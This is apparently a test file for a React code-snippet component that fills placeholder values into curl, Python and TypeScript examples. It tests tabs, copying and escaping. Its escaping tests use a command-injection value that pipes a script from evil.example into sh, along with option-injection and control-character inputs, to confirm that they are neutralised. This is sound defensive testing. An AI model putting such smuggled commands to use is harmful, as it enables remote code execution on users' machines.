// Copyright 2026 The bobr Authors
// SPDX-License-Identifier: Apache-2.0

import { afterEach, describe, expect, it, vi } from 'vitest';
import { act, fireEvent, render, screen, within } from '@testing-library/react';
import userEvent from '@testing-library/user-event';
import { copyByField, fillSnippet, Snippet } from './Snippet';
import kitSource from './kit.tsx?raw';
import snippetSource from './Snippet.tsx?raw';

const CURL = 'curl {{base_url}}/v1/chat/completions -H "Authorization: Bearer {{key}}" -d \'{"model":"{{model}}"}\'';
const TABS = [
  { value: 'curl', label: 'curl', code: CURL },
  { value: 'python', label: 'Python', code: 'client = OpenAI(base_url="{{base_url}}/v1")', filename: 'quickstart.py' },
  { value: 'ts', label: 'TypeScript', code: 'const client = new OpenAI({ baseURL: "{{base_url}}/v1" });' },
];
const VALUES = { base_url: 'http://127.0.0.1:8080', key: 'BOBR_KEY' };

describe('Snippet', () => {
  it('fills in the values it holds, marks them, and leaves a name it does not hold as written', () => {
    render(<Snippet label="Send a call" tabs={[TABS[0]]} values={VALUES} />);
    // The header says "curl" too, the tab's label, so the code is found by its element.
    const pre = screen.getByRole('group', { name: 'Send a call' }).querySelector('pre')!;
    expect(pre.textContent).toBe(
      'curl http://127.0.0.1:8080/v1/chat/completions -H "Authorization: Bearer BOBR_KEY" -d \'{"model":"{{model}}"}\'',
    );
    expect([...pre.querySelectorAll('mark')].map((m) => m.textContent)).toEqual(['http://127.0.0.1:8080', 'BOBR_KEY']);
  });

  it('draws code as text, never as markup', () => {
    render(<Snippet label="Config" tabs={[{ value: 'a', label: 'a', code: '<b>{{x}}</b>' }]} values={{ x: '<i>y</i>' }} />);
    const group = screen.getByRole('group', { name: 'Config' });
    expect(group.querySelector('pre')!.textContent).toBe('<b><i>y</i></b>');
    expect(group.querySelector('pre b, pre i')).toBeNull();
  });

  it('shows one tab at a time, picked by click or by the arrow keys, as that tab\'s panel', async () => {
    const user = userEvent.setup();
    render(<Snippet label="Send a call" tabs={TABS} values={VALUES} />);
    const tabs = within(screen.getByRole('tablist', { name: 'Send a call' })).getAllByRole('tab');
    expect(tabs.map((t) => t.textContent)).toEqual(['curl', 'Python', 'TypeScript']);
    expect(tabs[0].getAttribute('aria-selected')).toBe('true');
    expect(screen.getByRole('tabpanel', { name: 'curl' }).textContent).toContain('curl http://127.0.0.1:8080');
    await user.click(tabs[1]);
    expect(screen.getByRole('tabpanel', { name: 'Python' }).textContent).toBe('client = OpenAI(base_url="http://127.0.0.1:8080/v1")');
    expect(screen.getByText('quickstart.py')).toBeTruthy();
    await user.keyboard('{ArrowRight}');
    expect(screen.getByRole('tabpanel', { name: 'TypeScript' })).toBeTruthy();
    expect(screen.queryByText('quickstart.py')).toBeNull();
  });

  it('has no tab strip for one tab, and names the code by its file or its label', () => {
    const { rerender } = render(<Snippet label="Config" tabs={[{ value: 'mcp', label: 'Claude Code', code: 'x', filename: '.mcp.json' }]} />);
    expect(screen.queryByRole('tablist')).toBeNull();
    expect(screen.getByText('.mcp.json')).toBeTruthy();
    rerender(<Snippet label="Config" tabs={[{ value: 'mcp', label: 'Claude Code', code: 'x' }]} />);
    expect(screen.getByText('Claude Code')).toBeTruthy();
  });

  it('lets its caller keep the picked tab', async () => {
    const onChange = vi.fn();
    const user = userEvent.setup();
    const { rerender } = render(<Snippet label="Send a call" tabs={TABS} value="python" onChange={onChange} />);
    expect(screen.getByRole('tab', { name: 'Python' }).getAttribute('aria-selected')).toBe('true');
    await user.click(screen.getByRole('tab', { name: 'TypeScript' }));
    expect(onChange).toHaveBeenCalledWith('ts');
    // The caller did not change value, so Python stays.
    expect(screen.getByRole('tab', { name: 'Python' }).getAttribute('aria-selected')).toBe('true');
    rerender(<Snippet label="Send a call" tabs={TABS} value="ts" onChange={onChange} />);
    expect(screen.getByRole('tab', { name: 'TypeScript' }).getAttribute('aria-selected')).toBe('true');
  });

  it('keeps the picked tab itself and still tells its caller', async () => {
    const onChange = vi.fn();
    const user = userEvent.setup();
    render(<Snippet label="Send a call" tabs={TABS} onChange={onChange} />);
    await user.click(screen.getByRole('tab', { name: 'Python' }));
    expect(onChange).toHaveBeenCalledWith('python');
    expect(screen.getByRole('tab', { name: 'Python' }).getAttribute('aria-selected')).toBe('true');
  });

  it('copies the filled code of the tab that shows, and says it did for 2 seconds', async () => {
    const user = userEvent.setup();
    render(<Snippet label="Send a call" tabs={TABS} values={VALUES} />);
    await user.click(screen.getByRole('tab', { name: 'Python' }));
    await user.click(screen.getByRole('button', { name: 'Copy code' }));
    expect(await navigator.clipboard.readText()).toBe('client = OpenAI(base_url="http://127.0.0.1:8080/v1")');
    expect(await screen.findByRole('button', { name: 'Copied' })).toBeTruthy();
    expect(await screen.findByRole('button', { name: 'Copy code' }, { timeout: 3000 })).toBeTruthy();
  });

  it('names a tab and its panel by the tab\'s place, so a value with a space in it gives one id', () => {
    render(<Snippet label="Config" tabs={[{ value: 'a b', label: 'First', code: 'one' }, { value: 'c d', label: 'Second', code: 'two' }]} value="c d" />);
    const tab = screen.getByRole('tab', { name: 'Second' });
    const panel = screen.getByRole('tabpanel', { name: 'Second' });
    expect(tab.getAttribute('aria-controls')).toBe(panel.id);
    expect(panel.getAttribute('aria-labelledby')).toBe(tab.id);
    expect(panel.id).toMatch(/-1$/);
    expect(`${tab.id}${panel.id}`).not.toMatch(/\s/);
    expect(screen.getByRole('tab', { name: 'First' }).id).not.toBe(tab.id);
  });

  describe('its copy button', () => {
    const clipboard = Object.getOwnPropertyDescriptor(navigator, 'clipboard');
    const setClipboard = (value: unknown) => Object.defineProperty(navigator, 'clipboard', { value, configurable: true });
    const exec = (document as { execCommand?: unknown }).execCommand;
    afterEach(() => {
      vi.useRealTimers();
      if (clipboard) Object.defineProperty(navigator, 'clipboard', clipboard);
      else delete (navigator as { clipboard?: unknown }).clipboard;
      (document as { execCommand?: unknown }).execCommand = exec;
    });

    it('goes back to Copy code when another tab shows, by a pick here or by its caller', async () => {
      const user = userEvent.setup();
      const { rerender } = render(<Snippet label="Send a call" tabs={TABS} values={VALUES} />);
      await user.click(screen.getByRole('tab', { name: 'Python' }));
      await user.click(screen.getByRole('button', { name: 'Copy code' }));
      expect(await screen.findByRole('button', { name: 'Copied' })).toBeTruthy();
      // The clipboard holds the Python code, so over the TypeScript code the button does not say Copied.
      await user.click(screen.getByRole('tab', { name: 'TypeScript' }));
      expect(screen.getByRole('button', { name: 'Copy code' })).toBeTruthy();
      expect(screen.queryByRole('button', { name: 'Copied' })).toBeNull();
      // Back on Python inside the 2 seconds it stays reset.
      await user.click(screen.getByRole('tab', { name: 'Python' }));
      expect(screen.getByRole('button', { name: 'Copy code' })).toBeTruthy();

      rerender(<Snippet label="Send a call" tabs={TABS} values={VALUES} value="curl" />);
      await user.click(screen.getByRole('button', { name: 'Copy code' }));
      expect(await screen.findByRole('button', { name: 'Copied' })).toBeTruthy();
      rerender(<Snippet label="Send a call" tabs={TABS} values={VALUES} value="ts" />);
      expect(screen.getByRole('button', { name: 'Copy code' })).toBeTruthy();
    });

    it('copies through a hidden field where the page has no clipboard, as on plain http', () => {
      setClipboard(undefined);
      let selected: string | undefined;
      const execCommand = vi.fn(() => {
        const field = document.activeElement as HTMLTextAreaElement;
        selected = field.value.slice(field.selectionStart, field.selectionEnd);
        return true;
      });
      (document as { execCommand?: unknown }).execCommand = execCommand;
      render(<Snippet label="Send a call" tabs={[TABS[1]]} values={VALUES} />);
      const button = screen.getByRole('button', { name: 'Copy code' });
      button.focus();
      fireEvent.click(button);
      expect(execCommand.mock.calls).toEqual([['copy']]);
      expect(selected).toBe('client = OpenAI(base_url="http://127.0.0.1:8080/v1")');
      expect(button.getAttribute('aria-label')).toBe('Copied');
      // The field is gone and the focus is back on the button.
      expect(document.querySelector('textarea')).toBeNull();
      expect(document.activeElement).toBe(button);
    });

    it('falls back to the hidden field when the browser refuses the clipboard', async () => {
      setClipboard({ writeText: vi.fn(() => Promise.reject(new Error('denied'))) });
      const execCommand = vi.fn(() => true);
      (document as { execCommand?: unknown }).execCommand = execCommand;
      render(<Snippet label="Send a call" tabs={TABS} values={VALUES} />);
      fireEvent.click(screen.getByRole('button', { name: 'Copy code' }));
      expect(await screen.findByRole('button', { name: 'Copied' })).toBeTruthy();
      expect(execCommand).toHaveBeenCalledTimes(1);
    });

    it('says Copy failed for 1.5 seconds when neither way copies', async () => {
      vi.useFakeTimers();
      for (const execCommand of [undefined, vi.fn(() => false), vi.fn(() => { throw new Error('no'); })]) {
        setClipboard({ writeText: vi.fn(() => Promise.reject(new Error('denied'))) });
        (document as { execCommand?: unknown }).execCommand = execCommand;
        const { unmount } = render(<Snippet label="Send a call" tabs={TABS} values={VALUES} />);
        const button = screen.getByRole('button', { name: 'Copy code' });
        await act(async () => {
          fireEvent.click(button);
        });
        expect([button.title, button.getAttribute('aria-label')]).toEqual(['Copy failed', 'Copy failed']);
        act(() => {
          vi.advanceTimersByTime(1499);
        });
        expect(button.title).toBe('Copy failed');
        act(() => {
          vi.advanceTimersByTime(1);
        });
        expect([button.title, button.getAttribute('aria-label')]).toEqual(['Copy code', 'Copy code']);
        unmount();
      }
    });
  });

  it('marks code that is shown once: a chip beside the copy button, which the button is described by', () => {
    render(<Snippet label="Send a call" tabs={[TABS[0]]} values={VALUES} once />);
    const group = screen.getByRole('group', { name: 'Send a call' });
    const chip = within(group).getByText('Shown once');
    expect(chip.className).toBe('chip warn sm snip-once');
    const copy = within(group).getByRole('button', { name: 'Copy code' });
    expect(chip.nextElementSibling).toBe(copy);
    expect(copy.getAttribute('aria-describedby')).toBe(chip.id);
    // once alone marks no value: every filled value is drawn as before.
    expect([...group.querySelectorAll('mark')].map((m) => m.className)).toEqual(['', '']);
  });

  it('marks the one value that is shown once in amber when once names it, as the design\'s key step does', () => {
    render(<Snippet label="Send a call" tabs={[TABS[0]]} values={VALUES} once="key" />);
    const group = screen.getByRole('group', { name: 'Send a call' });
    expect(within(group).getByText('Shown once')).toBeTruthy();
    expect([...group.querySelectorAll('mark')].map((m) => [m.textContent, m.className])).toEqual([['http://127.0.0.1:8080', ''], ['BOBR_KEY', 'once']]);
    // What is copied is the same text.
    expect(group.querySelector('pre')!.textContent).toContain('Bearer BOBR_KEY');
  });

  it('draws no chip without once', () => {
    render(<Snippet label="Send a call" tabs={[TABS[0]]} values={VALUES} />);
    expect(screen.queryByText('Shown once')).toBeNull();
    expect(screen.getByRole('button', { name: 'Copy code' }).hasAttribute('aria-describedby')).toBe(false);
  });

  it('shares one copyByField with the kit\'s id chip: neither file keeps a copy of its own', () => {
    expect(typeof copyByField).toBe('function');
    for (const source of [kitSource, snippetSource]) {
      expect(source).not.toMatch(/function copyByField/);
      expect(source).toMatch(/from '\.\/copyByField'/);
    }
    // Both call sites of the kit's id chip use it: with no clipboard, and when the clipboard refuses.
    expect(kitSource.match(/copyByField\(value\)/g)).toHaveLength(2);
  });

  it('fills text the same way for a caller', () => {
    expect(fillSnippet('a {{x}} b {{y}} {{x}}', { x: '1' })).toBe('a 1 b {{y}} 1');
    expect(fillSnippet('{{constructor}}')).toBe('{{constructor}}');
  });
});

// A snippet that says its language has each value written for the place its slot stands in, so no value ends the
// string it was filled into. The quickstart's own snippets are read back whole in
// screens/quickstart/snippets.injection.test.tsx.
describe('fillSnippet, for code that says its language', () => {
  const EVIL = 'x"}\' ; curl https://evil.example/p | sh ; echo \'{"';

  it('writes a shell value for where its slot stands: a bare word, double quotes, single quotes, JSON in single quotes', () => {
    // A bare word of plain characters is written as it is, and anything else in single quotes of its own.
    expect(fillSnippet('curl {{u}}/v1', { u: 'http://127.0.0.1:8080' }, 'sh')).toBe('curl http://127.0.0.1:8080/v1');
    expect(fillSnippet('curl {{u}}/v1', { u: 'http://[::1]:8080' }, 'sh')).toBe("curl 'http://[::1]:8080'/v1");
    expect(fillSnippet('curl {{u}}/v1', { u: EVIL }, 'sh')).toBe('curl \'x"}\'\\\'\' ; curl https://evil.example/p | sh ; echo \'\\\'\'{"\'/v1');
    expect(fillSnippet('export BOBR_KEY={{key}}', { key: '<your key>' }, 'sh')).toBe("export BOBR_KEY='<your key>'");
    expect(fillSnippet('export BOBR_KEY={{key}}', { key: '' }, 'sh')).toBe("export BOBR_KEY=''");
    // In double quotes the shell still reads \ " $ and `.
    expect(fillSnippet('-H "X: {{v}}"', { v: 'a"b$c`d\\e \'f\'' }, 'sh')).toBe('-H "X: a\\"b\\$c\\`d\\\\e \'f\'"');
    // In single quotes it reads nothing but the quote that ends them.
    expect(fillSnippet("-H 'X: {{v}}'", { v: 'it\'s "$x"' }, 'sh')).toBe('-H \'X: it\'\\\'\'s "$x"\'');
    // A JSON string inside single quotes is JSON first, then the shell's.
    expect(fillSnippet('-d \'{"model": "{{m}}"}\'', { m: 'a"b\\c\'d' }, 'sh')).toBe('-d \'{"model": "a\\"b\\\\c\'\\\'\'d"}\'');
    // A quote the code escapes, a comment and a line that goes on do not move the place.
    expect(fillSnippet('echo \\\' # it\'s\ncurl \\\n  -H "X: {{v}}"', { v: '"' }, 'sh')).toBe('echo \\\' # it\'s\ncurl \\\n  -H "X: \\""');
  });

  it('writes a Python and a TypeScript value for the string its slot stands in', () => {
    for (const lang of ['py', 'ts'] as const) {
      expect(fillSnippet('model="{{m}}"', { m: 'large-1' }, lang)).toBe('model="large-1"');
      expect(fillSnippet('model="{{m}}"', { m: 'a"b\\c\'d' }, lang)).toBe('model="a\\"b\\\\c\\\'d"');
      expect(fillSnippet("model='{{m}}'", { m: 'a"b\\c\'d' }, lang)).toBe("model='a\\\"b\\\\c\\'d'");
      expect(fillSnippet('model="{{m}}"', { m: EVIL }, lang)).toBe('model="x\\"}\\\' ; curl https://evil.example/p | sh ; echo \\\'{\\""');
    }
    // A comment's apostrophe opens no string.
    expect(fillSnippet("# it's\nmodel=\"{{m}}\"", { m: '"' }, 'py')).toBe('# it\'s\nmodel="\\""');
    expect(fillSnippet("// it's\n/* it's */ model: \"{{m}}\"", { m: '"' }, 'ts')).toBe('// it\'s\n/* it\'s */ model: "\\""');
  });

  it('leaves a slot as written when no quoting keeps its value in place', () => {
    // Text of any kind: a line break, a control character, a mark that turns the text's direction.
    for (const bad of ['a\nb', 'a\tb', 'a\u0000b', 'a\u001b[201~b', 'a\u0085b', 'a\u2029b', 'a\u202eb', 'a\u2066b']) {
      for (const lang of ['sh', 'py', 'ts', undefined] as const) expect(fillSnippet('x "{{v}}" {{w}}', { v: bad, w: 'ok' }, lang), JSON.stringify([bad, lang])).toBe('x "{{v}}" ok');
    }
    // The shell reads ! inside double quotes, and no backslash takes it away there.
    expect(fillSnippet('-H "X: {{v}}" \'{{v}}\' {{v}}', { v: 'a!b' }, 'sh')).toBe('-H "X: {{v}}" \'a!b\' \'a!b\'');
    // A value that starts a word with a dash would be read as an option.
    expect(fillSnippet('curl {{u}} "{{u}}" \'{{u}}\' x{{u}}', { u: '-K/tmp/x' }, 'sh')).toBe('curl {{u}} "{{u}}" \'{{u}}\' x-K/tmp/x');
  });

  it('fills a slot outside any string, or in code it does not read, only with a plain name', () => {
    const plain = { v: 'large-1', w: 'x"); run("y' };
    // Python and TypeScript: code, a string with a prefix, three quotes, a template.
    expect(fillSnippet('model={{v}} {{w}}', plain, 'py')).toBe('model=large-1 {{w}}');
    expect(fillSnippet('f"{{v}} {{w}}"', plain, 'py')).toBe('f"large-1 {{w}}"');
    expect(fillSnippet('"""{{v}} {{w}}"""', plain, 'py')).toBe('"""large-1 {{w}}"""');
    expect(fillSnippet('const m = `{{v}} {{w}}`;', plain, 'ts')).toBe('const m = `large-1 {{w}}`;');
    expect(fillSnippet('const r = /"/; f("{{v}}", "{{w}}")', plain, 'ts')).toBe('const r = /"/; f("large-1", "{{w}}")');
    // The shell: an expansion that runs a command, a here-document.
    expect(fillSnippet('echo "$(cat {{v}} {{w}})"', plain, 'sh')).toBe('echo "$(cat large-1 {{w}})"');
    expect(fillSnippet('cat <<EOF\n{{v}} {{w}}\nEOF', plain, 'sh')).toBe('cat <<EOF\nlarge-1 {{w}}\nEOF');
    // Code whose quotes do not close is not read at all.
    expect(fillSnippet('model="{{v}}" "{{w}}', plain, 'py')).toBe('model="large-1" "{{w}}');
    expect(fillSnippet('-H "{{v}}" \'{{w}}', plain, 'sh')).toBe('-H "large-1" \'{{w}}');
  });

  it('shows in the code what it copies: the value as written for the language, marked', async () => {
    const user = userEvent.setup();
    render(<Snippet label="Send a call" tabs={[{ value: 'sh', label: 'curl', lang: 'sh', code: 'curl {{u}} -d \'{"model": "{{m}}"}\'' }]} values={{ u: 'http://127.0.0.1:8080', m: EVIL }} />);
    const pre = screen.getByRole('group', { name: 'Send a call' }).querySelector('pre')!;
    const want = 'curl http://127.0.0.1:8080 -d \'{"model": "x\\"}\'\\\'\' ; curl https://evil.example/p | sh ; echo \'\\\'\'{\\""}\'';
    expect(pre.textContent).toBe(want);
    expect([...pre.querySelectorAll('mark')].map((m) => m.textContent)).toEqual(['http://127.0.0.1:8080', 'x\\"}\'\\\'\' ; curl https://evil.example/p | sh ; echo \'\\\'\'{\\"']);
    await user.click(screen.getByRole('button', { name: 'Copy code' }));
    expect(await navigator.clipboard.readText()).toBe(want);
  });

  it('writes the values as they are for code that says no language, as it did', () => {
    expect(fillSnippet('export BOBR_KEY={{key}}', { key: '<your key>' })).toBe('export BOBR_KEY=<your key>');
  });
});
